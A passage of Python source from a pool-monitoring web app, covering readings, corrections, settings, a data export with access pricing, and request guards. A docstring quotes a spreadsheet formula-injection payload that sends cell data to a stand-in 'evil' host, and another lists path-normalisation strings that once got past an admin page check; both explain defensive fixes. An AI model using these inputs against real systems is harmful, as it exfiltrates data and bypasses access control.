    row["note"] = _s(data.get("note")).strip()[:200]

    out = os.path.join(config.data_dir(cfg), MANUAL_FILE)
    with locking.exclusive(config.data_dir(cfg), "manual"):
        existing = list(csv.DictReader(open(out))) if os.path.exists(out) else []
        # Same key as the collectors dedup on, so re-submitting a test corrects
        # it rather than recording the same water twice.
        prior = [r for r in existing if r.get("measured") == row["measured"]]
        keep = [r for r in existing if r.get("measured") != row["measured"]]
        replaced = len(existing) - len(keep)
        # A CORRECTION IS NOT A DELETION OF EVERYTHING ELSE.
        #
        # `row` starts blank and only the measures in THIS submission are
        # filled, so re-submitting one corrected number dropped the other four
        # from the row — a five-measure test became a one-measure test, and the
        # response said "replaced" without saying what had gone. The form does
        # not prefill, so the ordinary way to fix a mistyped pH deleted the
        # alkalinity, calcium, CYA and chlorine beside it.
        #
        # The measures carried over are named in the response, so "replaced" is
        # no longer the whole story the caller gets.
        carried = []
        if prior:
            was = prior[-1]
            for key in MANUAL_RANGE:
                if not row.get(key) and was.get(key):
                    row[key] = was[key]
                    carried.append(key)
            # The note is the person's own words about that reading; an empty
            # one in a partial resubmit is not an instruction to erase it.
            if not row.get("note") and was.get("note"):
                row["note"] = was["note"]
        keep.append(row)
        keep.sort(key=lambda r: r.get("measured", ""))
        locking.rewrite_locked(out, MANUAL_COLS, keep)
    audit.record("reading.manual", row["measured"],
                 f"{label}: " + ", ".join(f"{k}={row[k]}" for k in MANUAL_RANGE if row[k]),
                 by=who, cfg=cfg)
    return {"recorded": row["measured"], "measures": got,
            "replaced": bool(replaced), "carried": sorted(carried),
            "source": label}, None

def save_correction(data, cfg, who):
    """Drop or override one lab reading.

    Not a delete. Both labs return their whole history on every pull and the
    collectors dedup on the measurement timestamp, so a row removed from the CSV
    is put back by the next cron run — a fix that appears to work and undoes
    itself overnight. This records the correction instead, and the loaders apply
    it every time they read.
    """
    from . import corrections as CORR
    src = _s(data.get("source")).strip()
    measured = _s(data.get("measured")).strip()
    action = _s(data.get("action")).strip()
    if src not in CORR.SOURCES:
        return None, f"unknown source {src!r}"
    if not measured:
        return None, "which reading? a measured timestamp is needed"
    if action not in ("drop", "set", "keep"):
        return None, "action must be drop, set or keep"

    field = _s(data.get("field")).strip()
    value = data.get("value", "")
    if action == "set":
        if not re.fullmatch(r"[a-z_]{1,32}", field):
            return None, "that is not a measurement name"
        # Stored as text because that is what the CSV holds, but it has to BE a
        # number, AND a number this measurement could actually take — the same
        # check the by-hand reading form applies, which is what this route did
        # not do. See measure_value().
        value, err = measure_value(field, value)
        if err:
            return None, err

    try:
        CORR.record(src, measured, action, field, value,
                    _s(data.get("note")).strip(), who, cfg)
    except ValueError as e:
        return None, str(e)
    return {"corrected": src, "measured": measured, "action": action,
            "field": field}, None


def save_maintenance(data, cfg, who):
    """Mark a filter or a salt cell cleaned, the plumbing changed, or the
    WaterGuru pod's batteries replaced.

    equipment.py owns the record -- its columns, its tasks, the lock -- and
    this only reads the request. AUDITED like a dose, because it changes what
    a figure on Home is computed from: a mark resets the baseline the filter
    and the cell are judged against, so "why did the filter warning go away"
    must have an answer that names somebody.
    """
    from . import equipment
    task = _s(data.get("task")).strip()
    ts = _s(data.get("ts")).strip()
    when = None
    for fmt in ("%Y-%m-%dT%H:%M", "%Y-%m-%dT%H:%M:%S"):
        try:
            when = dt.datetime.strptime(ts, fmt); break
        except ValueError:
            pass
    # Empty is now; filled-in and unreadable is refused, for the reason
    # _log_chemical gives: a silently moved timestamp is worse than a refusal.
    if when is None and ts:
        return None, (f"could not read the time {ts!r} — expected "
                      f"YYYY-MM-DDTHH:MM. Leave it empty to mark it as now.")
    try:
        row = equipment.record(task, cfg, by=who,
                               note=_s(data.get("note")).strip(), at=when,
                               inches=_s(data.get("inches")).strip())
    except ValueError as e:
        return None, str(e)
    audit.record("maintenance", row["task"],
                 equipment.TASKS[row["task"]] + f" at {row['ts']}"
                 + (f", {row['inches']} in" if row.get("inches") else "")
                 + (f" — {row['note']}" if row["note"] else ""),
                 by=who, cfg=cfg, id=row["id"])
    return {"marked": row}, None


def combined_volume(pool_gal, spa_gal, shares):
    """Which body of water a dose is measured against.

    One expression, two callers. It lived only inside save_pool_shape, so the
    Settings checkbox -- whose own label promises "the figures stay separate
    either way, so this can change later without re-tracing anything" -- wrote
    spa_shares_water to config.toml and recomputed NOTHING. Unticking it left
    the combined pool+spa figure in place and every dose on Chemicals and Pool
    chemistry kept multiplying through hundreds of gallons the product had just
    been told were behind a valve, while the save reported success.
    """
    return (pool_gal or 0) + (spa_gal or 0) if shares else (pool_gal or 0)


def _not_durable(cfg):
    """Why a config write here would not survive, or None.

    REFUSE A SAVE THAT WILL NOT SURVIVE. When POOLHOUND_DATA is set this is a
    deployment with a durable data directory, and a config.toml anywhere else
    is inside the container -- so every setting written to it (volume, targets,
    notification settings) is destroyed by the next --force-recreate while the
    page reports each save as succeeding. Better to refuse and say where the
    file belongs than to accept and lose it silently.
    """
    durable = os.environ.get("POOLHOUND_DATA")
    if durable:
        want = os.path.join(os.path.expanduser(durable), "config.toml")
        have = os.path.abspath(cfg.get("_source") or "")
        if have != os.path.abspath(want):
            return (f"this install keeps its data in {durable}, but the "
                    f"config it loaded is at {have} — which is not durable "
                    f"here, so a saved setting would be lost on the next "
                    f"rebuild. Move it to {want} and restart.")
    return None


def pause_status(cfg):
    """What the Settings page shows about the pause. Fetched live: the page is
    rendered in another process, and a pause ends on its own."""
    from . import mailpause
    st = mailpause.state(cfg)
    return {"email": bool((cfg.get("notify") or {}).get("email")),
            "paused": st["paused"], "forever": st["forever"],
            "until": st["until"].isoformat() if st["until"] else None,
            "line": mailpause.describe(st), "held": len(mailpause.held(cfg)),
            "durations": list(mailpause.DURATIONS)}


def pause_email(data, cfg, who="local"):
    """Pause email for a while, until resumed, or resume it now.

    Starting a pause sends one email saying so, past the pause itself: with two
    addresses on the list, the other person is otherwise left wondering why the
    pool went quiet. Resuming sends the held summary at once rather than at
    the watchdog's next run.
    """
    from . import mailpause, watch
    err = _not_durable(cfg)
    if err:
        return None, err
    try:
        hours = data.get("hours")
        updates = mailpause.updates_for(
            hours=int(hours) if hours not in (None, "") else None,
            forever=bool(data.get("forever")), resume=bool(data.get("resume")))
    except (TypeError, ValueError) as e:
        return None, str(e)
    edit_toml(cfg["_source"], updates)
    cfg = config.load()
    st = mailpause.state(cfg)
    what = mailpause.describe(st)
    audit.record("notify.pause", "resume" if data.get("resume") else
                 ("forever" if st["forever"] else f"{hours}h"), what, by=who, cfg=cfg)
    out = pause_status(cfg)
    if not cfg.get("notify", {}).get("email"):
        return out, None
    from . import mail
    if data.get("resume"):
        n, ok, e = mailpause.flush(cfg, lambda a: watch.send_email(
            cfg, watch._with_url(a, cfg)))
        out.update(summarised=n, summary_error=None if ok else e,
                   held=len(mailpause.held(cfg)))
    else:
        ok, e = watch.send_email(cfg, watch._with_url(mail.Alert(
            subject=what.rstrip("."), detail=(
                f"{what} Alerts are held and listed in one email when it "
                f"ends. Critical alarms still send: free chlorine near zero, a "
                f"heater firing with no flow, the spa too hot, freezing air "
                f"with the pump stopped, a schedule that did not switch "
                f"something off. Resume on the Settings tab at any time.")),
            cfg))
        out.update(notice_sent=ok, notice_error=None if ok else e)
    return out, None


def save_settings(data, cfg):
    err = _not_durable(cfg)
    if err:
        return None, err
    updates, bad = {}, []
    for field, raw in data.items():
        if field not in SETTABLE:
            continue                      # ignored, never merged blindly
        section, key, coerce = SETTABLE[field]
        try:
            val = coerce(raw)
        except (TypeError, ValueError):
            val = None
        if val is None:
            bad.append(field)
        else:
            updates[(section, key)] = val        # may be CLEAR
    if bad:
        # NAME THE FIELD AND SAY WHAT WOULD BE ACCEPTED. Still all-or-nothing:
        # the browser posts the whole form, and applying the half of a form that
        # parsed would leave the install in a state nobody typed — a volume from
        # this save beside a sanitiser from the last one. So the whole save is
        # refused, and the refusal has to carry enough for the person to fix it
        # in one go, because they cannot find the bad field by elimination.
        return None, "nothing was saved — " + "; ".join(
            f"{f}: {WHY.get(f, 'that value was not accepted')}"
            for f in sorted(bad))
    if not updates:
        return None, "nothing to save"

    # Changing which body of water a dose is diluted by changes the volume that
    # dose is measured against. Both figures are already on disk, side by side,
    # displayed disabled two fields to the left of the checkbox -- so the answer
    # is derivable and nothing derived it. Reported back as a derived value, so
    # the page can show what it became rather than implying nothing moved.
    derived = {}
    if ("pool", "spa_shares_water") in updates:
        pool_only = num_or_none((cfg.get("pool") or {}).get("pool_only_gallons"))
        spa_only = num_or_none((cfg.get("pool") or {}).get("spa_gallons"))
        if pool_only is not None:
            shares = bool(updates[("pool", "spa_shares_water")])
            gal = combined_volume(pool_only, spa_only or 0, shares)
            updates[("pool", "volume_gallons")] = float(gal)
            derived["pool.volume_gallons"] = float(gal)

    # A NEW POSTAL CODE MOVES THE WEATHER, and only a place the geocoder can
    # vouch for is allowed to. Looked up before anything is written, so a code
    # that matches nowhere refuses the whole save -- the same all-or-nothing as
    # a bad field -- rather than storing a code beside coordinates for
    # somewhere else. Asked only when the code or country CHANGED (the browser
    # posts the whole form on every save) or no coordinates exist yet.
    postal = updates.get(("weather", "postal_code"))
    if postal is not None and postal is not CLEAR:
        wx = cfg.get("weather") or {}
        was_country = str(wx.get("country") or "US").upper()
        country = updates.get(("weather", "country")) or was_country
        if (postal != str(wx.get("postal_code") or "").upper()
                or country != was_country
                or wx.get("latitude") in (None, "")):
            try:
                lat, lon, place = weather.geocode(postal, country)
            except ValueError as e:
                return None, f"nothing was saved — weather_postal: {e}"
            updates[("weather", "latitude")] = lat
            updates[("weather", "longitude")] = lon
            updates[("weather", "place")] = place or postal
            derived["weather.place"] = place or postal
            derived["weather.latitude"] = lat
            derived["weather.longitude"] = lon

    edit_toml(cfg["_source"], updates)
    out = {"saved": {f"{s}.{k}": ("(cleared)" if v is CLEAR else v)
                     for (s, k), v in updates.items()}}
    if derived:
        out["derived"] = derived
    return out, None


def num_or_none(v):
    try:
        f = float(v)
    except (TypeError, ValueError):
        return None
    return f if math.isfinite(f) else None


# ---------------------------------------------------------------- export
# The owner's own history, in a form they can keep.
#
# There was no route at all: the record lives on an Azure Files share mounted on
# a VM they do not log into, behind a managed identity that belongs to the VM,
# and the site is behind Entra. Their only two routes to a multi-year history of
# their own pool were `az ssh` to the server or an Azure portal sign-in. Printing —
# the de facto export — prints forty rows of nine thousand.
#
# An allowlist of names, not a path the caller supplies: this reads files from
# the data directory and a caller-chosen filename is a directory traversal
# waiting to be written. Anything not named here cannot be fetched.
# What each file COSTS to read. Priced by the DATA, not by the route.
#
# /api/export needs admin because "a view account could download every reading,
# every dose, every settings change and audit.csv itself -- the record of who
# did what". /api/rows was then added at `view`, reading the same allowlist out
# of the same directory, and a view account could page the entire audit log 500
# rows at a time. Both tables agreed with themselves, so the authz selftest
# passed; nothing asked whether two routes over the same bytes cost the same.
#
# A file absent from here costs `admin`, so a new one is shut until somebody
# prices it -- the direction access.NEEDS already chose for routes.
FILE_NEEDS = {
    "samples.csv":     "view",   # equipment state, already on the public page
    "readings.csv":    "view",
    "lab.csv":         "view",
    "leslies.csv":     "view",
    "manual.csv":      "view",
    "wg_targets.csv":  "view",
    "corrections.csv": "view",
    # Public weather for a location rounded to 0.1 degree -- the same pair
    # the Collection tab, which is `view`, prints as what is sent.
    "weather.csv":     "view",
    "chemicals.csv":   "operate",  # what was added, and who added it
    "maintenance.csv": "operate",  # what was cleaned, and who said so
    "pool_shape.json": "operate",
    "audit.csv":       "admin",    # who changed what, including credentials
}

EXPORTABLE = {
    "samples.csv":     "AqualinkD equipment samples",
    "readings.csv":    "WaterGuru pod readings",
    "lab.csv":         "WaterGuru lab results",
    "leslies.csv":     "Leslie's lab results",
    "manual.csv":      "Readings entered by hand",
    "chemicals.csv":   "Doses logged",
    "stock.csv":       "Chemicals bought and counted",
    "corrections.csv": "Corrections applied to readings",
    "audit.csv":       "Who changed what",
    "maintenance.csv": "Filter and cell cleanings, plumbing changes and pod batteries marked",
    "wg_targets.csv":  "WaterGuru's own target ranges",
    "weather.csv":     "Daily weather at the pool, from Open-Meteo",
    # NOT a CSV, and the only artefact in here the owner made by hand rather
    # than collected. Twenty minutes of tracing an outline over a photograph,
    # with its scale point, depth model, ledge and bench -- on the tab whose
    # whole argument is that a traced outline beats a remembered 0.85 -- and it
    # could not be got out of the product. The photograph is deliberately never
    # stored, so this JSON is the entire record of that work.
    "pool_shape.json": "The traced pool and spa outline",
}

_FORMULA_LEAD = ("=", "+", "-", "@", "\t", "\r")


def spreadsheet_safe(cell):
    """A CSV cell a spreadsheet will show rather than evaluate.

    The exports are opened in Excel, Numbers and Sheets, and every one of them
    treats a cell starting = + - @ (or a tab or CR before one) as a FORMULA.
    Several columns hold text somebody else chose -- a dose note, an identity
    header, a collector's message in runs.csv, a vendor's own field -- so
    `=HYPERLINK("https://evil.example.com/?"&A1, "open")` in a note became a
    live link carrying the neighbouring cell. The OWASP remedy: a leading
    apostrophe, which every spreadsheet reads as "this is text" and hides.

    A negative number is a formula by this rule too, and is prefixed with the
    rest: a reading of -0.2 arrives as the text '-0.2, which is the honest cost
    of a rule that cannot tell a number from an expression without evaluating it.
    """
    s = "" if cell is None else str(cell)
    return "'" + s if s.startswith(_FORMULA_LEAD) else s


def export_one(name, cfg):
    """One file, as bytes. None when the name is not exportable or not there.

    A CSV is rewritten cell by cell through spreadsheet_safe(); the JSON
    outline is not a spreadsheet and goes as it is.
    """
    if name not in EXPORTABLE:
        return None
    p = os.path.join(config.data_dir(cfg), name)
    if not os.path.exists(p):
        return None
    if not name.endswith(".csv"):
        with open(p, "rb") as f:
            return f.read()
    import io
    out = io.StringIO()
    w = csv.writer(out, lineterminator="\n")
    with open(p, newline="", encoding="utf-8", errors="replace") as f:
        for row in csv.reader(f):
            w.writerow([spreadsheet_safe(c) for c in row])
    return out.getvalue().encode("utf-8")

# How many rows one /api/rows call may return. A year of samples is ~35,000
# rows and nobody wants that in a fetch; the caller pages by narrowing the
# dates, and the response says when it truncated so the page can say so too.
ROWS_MAX = 500

def pod_status(data=None):
    """The WaterGuru pod(s) as the newest saved pull describes them, or None.

    Read from data/raw/wg-*.json, which collect_wg.py writes on every pull, so
    asking costs WaterGuru nothing: their API asks for one or two calls a day.
    Only fields about the device itself (battery, signal, last connection),
    nothing about the water. A file that will not parse is None, not a 500.
    """
    import glob
    d = data or config.data_dir()
    files = sorted(glob.glob(os.path.join(d, "raw", "wg-*.json")))
    if not files:
        return None
    try:
        with open(files[-1]) as f:
            raw = json.load(f)
    except (OSError, ValueError):
        return None
    if not isinstance(raw, dict):
        return None
    pods = []
    for wb in raw.get("waterBodies") or []:
        for p in (wb.get("pods") or []) if isinstance(wb, dict) else []:
            if not isinstance(p, dict):
                continue
            pod = p.get("pod") or {}
            batt = next((x for x in p.get("refillables") or []
                         if isinstance(x, dict) and x.get("type") == "BATT"), {})
            rssi = p.get("rssiInfo") or {}
            pods.append({
                "pod_id": pod.get("podId") or p.get("podId"),
                "water_body": wb.get("name") or "",
                "mac": pod.get("wifiId") or "",
                "last_connected": pod.get("lastCxnTime") or "",
                "battery_pct": batt.get("pctLeft"),
                "battery_status": batt.get("status") or "",
                "battery_left": batt.get("timeLeftText") or "",
                "rssi": rssi.get("rssi"),
                "rssi_desc": rssi.get("desc") or "",
                "rssi_time": rssi.get("rssiTime") or "",
            })
    # When the pull ran: the file name's stamp, wg-YYYYMMDD-HHMM.json, local time.
    m = re.search(r"wg-(\d{8})-(\d{4})\.json$", files[-1])
    pulled = f"{m[1][:4]}-{m[1][4:6]}-{m[1][6:]}T{m[2][:2]}:{m[2][2:]}" if m else ""
    return {"pulled": pulled, "pods": pods}


def rows_slice(name, cfg, since="", until="", limit=ROWS_MAX):
    """A date-bounded slice of one CSV, newest first.

    WHY THIS EXISTS

    The data tables render at most MAX_RENDER rows and show DEFAULT_SHOW of
    them, and they say so -- "showing 40 of 387", "11,120 older rows were not
    searched". That honesty was added because silent truncation is the worse
    failure. But admitting a limit is not the same as lifting it: on this
    install the controller writes 96 rows a day, so by the time a reader wants
    last month the page cannot reach it at all and the only route to it was
    downloading the whole file.

    Allowlisted by name, like export_one, because this reads files from the
    data directory and a caller-supplied path is a directory traversal waiting
    to be written.
    """
    if name not in EXPORTABLE or not name.endswith(".csv"):
        return None
    p = os.path.join(config.data_dir(cfg), name)
    if not os.path.exists(p):
        return None
    # CORRECTIONS ARE APPLIED HERE TOO, because this slice REPLACES the table
    # that was built with them.
    #
    # This read the CSV raw while the table it overwrites comes from
    # render.rows(), which applies corrections.csv — so one click on Fetch
    # resurrected a reading the owner had explicitly dropped and reverted a
    # corrected value, in place, with no notice. Measured: render.rows("lab.csv")
    # gave ta 73 where /api/rows gave 95, and /api/rows returned the 2026-05-21
    # Leslie's row the owner had dropped.
    #
    # The comment that used to sit here said these are "the same names the
    # loaders use, so a slice cannot disagree with the table it fills". The
    # column names were the same and the READ was not. CLAUDE.md: "render.py
    # owns the loaders... Two tabs must not be able to disagree about what the
    # current alkalinity is" — and corrections exist precisely so that a fix
    # does not undo itself.
    from . import render as _render
    TS = ("ts", "measured", "at", "recorded")
    out, total = [], 0
    with open(p, newline="") as f:
        _all = list(csv.DictReader(f))
    _src = _render.CORRECTABLE.get(name)
    if _src:
        from . import corrections as _CORR
        _all = _CORR.apply(_all, _src)
    for r in _all:
        key = next((r.get(c) for c in TS if r.get(c)), "")
        if since and key < since:
            continue
        # `until` INCLUDES the day it names. These are string compares
        # against ISO timestamps, so a bare "2026-08-03" sorts before
        # "2026-08-03T00:13:00" and excluded the whole of the third -- an
        # off-by-one-day that reads as missing data rather than as a
        # boundary choice. A caller who wants an exclusive bound passes a
        # full timestamp.
        if until and key > (until + "\uffff" if len(until) <= 10 else until):
            continue
        total += 1
        out.append(r)
    out.sort(key=lambda r: next((r.get(c) for c in TS if r.get(c)), ""), reverse=True)
    return {"file": name, "rows": out[:limit], "matched": total,
            "returned": min(total, limit),
            # Say it, rather than leaving the caller to infer it from a count
            # that happens to equal the cap.
            "truncated": total > limit, "limit": limit}


def export_zip(cfg):
    """Everything, as a zip. Built in memory — the whole history is a few MB."""
    import io, zipfile
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        readme = ["poolhound export", "=" * 16, ""]
        for name, what in EXPORTABLE.items():
            blob = export_one(name, cfg)
            if blob is None:
                continue
            z.writestr(f"poolhound/{name}", blob)
            # Line counts describe a CSV. For the JSON outline they would be
            # meaningless, so it gets its size instead of a number that looks
            # like a row count and is not one.
            if name.endswith(".csv"):
                readme.append(f"{name:18} {what}  ({blob.count(chr(10).encode()[0])} lines)")
            else:
                readme.append(f"{name:18} {what}  ({len(blob):,} bytes)")
        readme += ["", "These are the files poolhound stores, with one change: a CSV cell",
                   "that starts with = + - @ (which a spreadsheet would run as a",
                   "formula) carries a leading ' so it opens as text. Corrections",
                   "in corrections.csv are applied when the page is rendered and are",
                   "NOT folded into readings.csv — the raw response is kept as the",
                   "record of what the lab actually said.",
                   "",
                   # The README asserted completeness, so an owner who exported
                   # before a rebuild believed they had everything and then had
                   # to re-enter every setting. Say what is left out and why.
                   "What is NOT here: config.toml, which holds this install's",
                   "settings and the PATHS to its credentials. It is deliberately",
                   "left out so an export can be shared without thinking about it.",
                   "Copy it yourself from the data directory if you are moving",
                   "the install rather than taking your history elsewhere.",
                   "",
                   "pool_shape.json reloads on the Pool Volume tab. The photograph",
                   "it was traced over is never stored, by design, so choose the",
                   "picture again if you want to re-trace it — the depths and the",
                   "volume work without it."]
        z.writestr("poolhound/README.txt", "\n".join(readme) + "\n")
    return buf.getvalue()

class Handler(http.server.SimpleHTTPRequestHandler):
    # THE TYPES THE SITE SERVES ARE NAMED HERE, not guessed from the host.
    # The base class falls back to `mimetypes`, whose answer is the Python
    # version's and the machine's: .webp entered the standard table in 3.13,
    # and the image runs 3.12 with no /etc/mime.types, so every landing-page
    # card went out as application/octet-stream beside `nosniff` -- while a
    # workstation on 3.14 answered image/webp and every gate there passed.
    extensions_map = {**http.server.SimpleHTTPRequestHandler.extensions_map,
                      ".html": "text/html", ".webp": "image/webp",
                      ".png": "image/png", ".svg": "image/svg+xml"}

    def list_directory(self, path):
        """Never. A directory index is not a page this product has.

        With an un-rendered site volume the base class served an index of / --
        a 200 that advertised admin.html by name and contained nothing else.
        Failing closed here means a missing render reads as a missing render.
        """
        self.send_error(404, "no such page")
        return None

    # True while answering a HEAD. See do_HEAD.
    _head_only = False

    # ------------------------------------------- connection-level bounds
    # See HEADER_DEADLINE_S and RESERVED_CONNECTIONS, beside the Server.
    def setup(self):
        super().setup()
        _watch_headers(self.connection)

    def finish(self):
        _headers_done(self.connection)
        super().finish()

    def parse_request(self):
        ok = super().parse_request()
        _headers_done(self.connection)
        if ok and self.on_reserve() and not self.may_use_reserve():
            self._json(503, {"error": "the server is busy", "retry": True})
            return False
        return ok

    def on_reserve(self):
        """Was this connection admitted on a reserved slot?"""
        kinds = getattr(self.server, "_kind", None) or {}
        return kinds.get(id(self.request)) == "reserve"

    def may_use_reserve(self):
        """The agent with a valid Bearer, or a write with the session token."""
        path = (self.path or "").split("?")[0]
        if path.startswith("/api/agent/"):
            ok, _unavailable = self.agent_ok()
            return ok
        return self.command == "POST" and self.token_ok()

    def __init__(self, *a, **kw):
        super().__init__(*a, directory=config.site_dir(config.load()), **kw)

    def do_HEAD(self):
        """Exactly what GET would answer, minus the body.

        A BOUNDARY IS A PROPERTY OF THE REQUEST, NOT OF THE METHOD. Both guards
        that are supposed to be unconditional — the Host check against DNS
        rebinding and the /admin.html sign-in check — were attached to do_GET and
        do_POST, and SimpleHTTPRequestHandler's inherited do_HEAD walked past
        both. No body came back, but the Content-Length and Last-Modified of the
        AUTHENTICATED build did, to an anonymous caller, with any Host it liked:
        the Last-Modified is the timestamp of the last settings write, so a
        poller learned when the household touched the pool and roughly how much
        the private page had changed. `HEAD /admin.html` answered 200 while
        `GET /admin.html` answered 401, and `HEAD` with a forged Host answered
        200 while `GET` answered 421.

        So HEAD runs do_GET with the body suppressed, rather than a second copy
        of the gate list that can drift out of step with the first. The flag is
        read by _json, _download and the static branch — the three places that
        write a body — which is also what makes the response headers identical
        to the ones GET would have sent, as HEAD is defined to be.
        """
        self._head_only = True
        try:
            self.do_GET()
        finally:
            self._head_only = False

    def _serve_static(self):
        """The file handler, honouring _head_only -- and, for a page, its ETag.

        A page is revalidated on every use (headers.cache_control), so the
        answer to an unchanged one is a 304 with no body. The tag is the file's
        size and mtime, the same two facts the CSP for it is keyed on.
        """
        self._etag = None
        if HDR.is_page(self.path):
            try:
                target = self.translate_path(self.path)
                if os.path.isdir(target):
                    target = os.path.join(target, "index.html")
                self._etag = HDR.etag_for_file(target)
            except Exception:                    # noqa: BLE001
                self._etag = None
            if self._etag and HDR.etag_matches(
                    self.headers.get(HDR.IF_NONE_MATCH_HEADER), self._etag):
                self.send_response(304)
                self.end_headers()
                return
        if self._head_only:
            f = self.send_head()
            if f:
                f.close()
            return
        return super().do_GET()

    def log_message(self, fmt, *args):
        # The credential route is logged by name only. Bodies are never logged
        # anywhere, but naming the route in the same breath as a password is the
        # kind of habit that eventually puts one in a file.
        if "/api/" in (self.path or ""):
            sys.stderr.write("  %s %s\n" % (self.command, self.path))

    def _download(self, blob, filename, ctype):
        """Send bytes as a file. The filename is ours, never the caller's."""
        safe = re.sub(r"[^A-Za-z0-9._-]", "_", filename)[:80]
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(blob)))
        self.send_header("Content-Disposition", f'attachment; filename="{safe}"')
        self.send_header(HDR.CACHE_HEADER, HDR.NO_STORE)
        self.end_headers()
        if not self._head_only:
            self.wfile.write(blob)

    def _json(self, code, body):
        # allow_nan=False. A volume of "1e400" coerced to float('inf') and this
        # emitted the bare token Infinity, which is not JSON: the browser's save
        # handler threw parsing the response to a write that had SUCCEEDED, and
        # took the rest of the page script with it — the failure mode this
        # codebase already has history with. A non-finite number now fails here,
        # loudly, instead of reaching a parser that cannot read it.
        try:
            raw = json.dumps(body, allow_nan=False).encode()
        except ValueError:
            raw = json.dumps({"error": "the server computed a value that is not a "
                                       "finite number; nothing was saved"}).encode()
            code = 500
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.send_header(HDR.CACHE_HEADER, HDR.NO_STORE)
        self.end_headers()
        if not self._head_only:
            self.wfile.write(raw)

    # ---------------------------------------------------------------- guards
    def decided_path(self):
        """The request path as the FILE HANDLER will resolve it.

        SimpleHTTPRequestHandler percent-decodes and normalises inside
        translate_path — after do_GET has already decided, from the raw
        self.path, whether this request needs an identity. So the gate below was
        deciding about a different string than the one that chose the file, and
        /./admin.html, //admin.html, /foo/../admin.html and /%2e/admin.html each
        served the full authenticated build to an anonymous caller while plain
        /admin.html was correctly refused.

        Production was never exposed, because Caddy normalises before proxying.
        That is exactly why this mattered: this check exists for the day the
        proxy rule stops matching, and its own comment promises it holds
        "whatever the proxy did with the path". Deciding on the resolved path is
        what makes that true.
        """
        p = urllib.parse.unquote(self.path.split("?")[0].split("#")[0])
        p = posixpath.normpath(p)
        # POSIX keeps a leading "//" as significant; a URL path does not.
        while p.startswith("//"):
            p = p[1:]
        return p

    def host_ok(self):
        """Reject a forged Host, which is what DNS rebinding looks like here."""
        return (self.headers.get("Host") or "").lower() in ALLOWED_HOSTS

    def origin_ok(self):
        """No Origin means it was not a browser. An Origin that is not ours is
        a cross-site request and is refused whatever it claims to be."""
        o = self.headers.get("Origin")
        return o is None or o in ALLOWED_ORIGINS

    def token_ok(self):
        return same_secret(self.headers.get(TOKEN_HEADER, ""), TOKEN)

    def client_key(self):
        """Which client this is, for the public rate limit.

        Behind the proxy every peer is Caddy, so the peer address names one
        client for the whole internet. Caddy's reverse_proxy sets
        X-Forwarded-For, and the RIGHT-MOST entry is the address Caddy itself
        saw -- anything to its left is what the client claimed and is never
        read. Only believed when the request came through the proxy (the
        proxy secret matches, or none is configured on a public host); a direct
        caller is keyed by its own socket.
        """
        peer = (self.client_address or ("",))[0] or "-"
        through_proxy = PUBLIC_HOST and (
            not PROXY_SECRET or same_secret(
                (self.headers.get(PROXY_AUTH_HEADER) or "").strip(), PROXY_SECRET))
        if through_proxy:
            xff = [p.strip() for p in (self.headers.get("X-Forwarded-For") or "").split(",")]
            if TUNNEL_CLIENT_HOP and len(xff) == 2 and xff[0] and xff[1]:
                return xff[0][:64]
            if xff and xff[-1]:
                return xff[-1][:64]
        return peer

    def content_length(self, limit):
        """(n, None) for an acceptable Content-Length, or (None, (code, msg)).

        A NEGATIVE length passed every `n > limit` test there was, and
        rfile.read(-1) reads to EOF -- so every body cap on every route could
        be stepped round with one minus sign.
        """
        raw = (self.headers.get("Content-Length") or "0").strip()
        if not re.fullmatch(r"\d{1,12}", raw):
            return None, (400, "Content-Length must be a whole number of bytes")
        n = int(raw)
        if n > limit:
            return None, (413, "too large")
        return n, None

    def read_body(self, n, deadline_s=None, min_rate=None, grace_s=UPLOAD_GRACE_S,
                  clock=time.monotonic):
        """Exactly n bytes, in chunks, or None if they do not all arrive.

        Each recv is bounded by the socket timeout (Handler.timeout); the
        deadline bounds the whole, so a client dripping a byte at a time cannot
        hold the thread, or an upload, indefinitely. `min_rate` (bytes a
        second) drops a body that is arriving slower than that once `grace_s`
        has passed.
        """
        start = clock()
        end = start + deadline_s if deadline_s else None
        # read1, not read: a buffered read(n) loops over recv until it has n
        # bytes, so the deadline would be checked once per megabyte of drip.
        rd = getattr(self.rfile, "read1", self.rfile.read)
        parts, got = [], 0
        while got < n:
            now = clock()
            if end is not None and now > end:
                return None
            if min_rate and now - start > grace_s and got / (now - start) < min_rate:
                return None
            chunk = rd(min(1 << 20, n - got))
            if not chunk:
                return None
            parts.append(chunk)
            got += len(chunk)
        return b"".join(parts)

    def agent_ok(self):
        """Bearer auth for the agent, which cannot do an interactive login.

        Compared in constant time, and a missing token on this side means the
        route is closed rather than open — an unconfigured server must not
        accept an unauthenticated agent.

        Returns (ok, unavailable). `unavailable` separates "this server has no
        token configured, so the answer is no" from "this server could not find
        out", which used to be the same 403 and the same silence.
        """
        # THE HEADER IS ASKED FOR BEFORE THE CREDENTIAL STORE. This looked the
        # token up first, so every anonymous request to an agent route -- a
        # scanner, a crawler -- cost a Key Vault round trip, and a failing
        # vault is not negatively cached (vault.py). No Bearer, no lookup.
        got = (self.headers.get("Authorization") or "")
        if not got.startswith("Bearer ") or not got[7:].strip():
            return False, False
        presented = got[7:].strip()
        want = agent_token()
        if not want:
            return False, bool(_agent_token_error[0])
        if same_secret(presented, want):
            _on_previous_token[0] = 0.0
            return True, False
        # THE SECOND SLOT, AND ONLY INSIDE ITS WINDOW. With one token there was
        # no correct order to rotate in: whichever end you wrote first, the
        # other was refused until somebody reached it, and the samples inside
        # that gap are gone. vault.agent_token_previous() is None whenever no
        # rotation is in progress, which is nearly always, and it already
        # refuses a slot with no deadline, an unreadable deadline, a deadline
        # that has passed, and a value identical to the current token.
        prev = vault.agent_token_previous()
        if prev and same_secret(presented, prev[0]):
            # RECORDED, because a rotation nobody finishes looks exactly like
            # one that is done. /api/health reports this, so the half-finished
            # state is on the page rather than in somebody's memory.
            _on_previous_token[0] = time.time()
            return True, False
        return False, False

    def pod_read_ok(self):
        """Bearer auth for GET /api/agent/pod, against the pod read token only.

        Header first, store second, as agent_ok() does: no Bearer, no vault
        lookup. No token configured means closed.
        """
        got = (self.headers.get("Authorization") or "")
        if not got.startswith("Bearer ") or not got[7:].strip():
            return False
        want = vault.pod_read_token()
        return bool(want) and same_secret(got[7:].strip(), want)

    def roles(self):
        """The identity provider's roles for this request, or ().

        Believed exactly as far as the identity is: only when whoami() names a
